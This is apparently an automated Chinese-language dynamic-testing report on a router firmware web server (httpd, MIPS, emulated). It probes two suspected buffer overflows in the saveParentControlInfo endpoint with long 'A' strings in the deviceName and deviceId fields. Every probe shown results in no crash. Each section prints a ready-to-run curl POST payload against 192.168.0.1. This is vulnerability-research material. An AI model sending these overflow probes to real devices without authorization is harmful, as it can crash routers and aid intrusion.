# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261231c/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 0 · `saveParentControlInfo` → sprintf[bof]

- 结论：**未打出崩溃**
- 源：websGetVar(deviceName) · via `a1` · 端点 `saveParentControlInfo`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `deviceName` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `deviceName` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `deviceName` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `deviceName` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `deviceName` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/saveParentControlInfo" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "deviceName=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

## 链 1 · `saveParentControlInfo` → strcpy[bof]

- 结论：**未打出崩溃**
- 源：websGetVar(deviceId) · via `Var` · 端点 `saveParentControlInfo`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `deviceId` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `deviceId` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `deviceId` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `deviceId` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `deviceId` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/saveParentControlInfo" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "deviceId=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

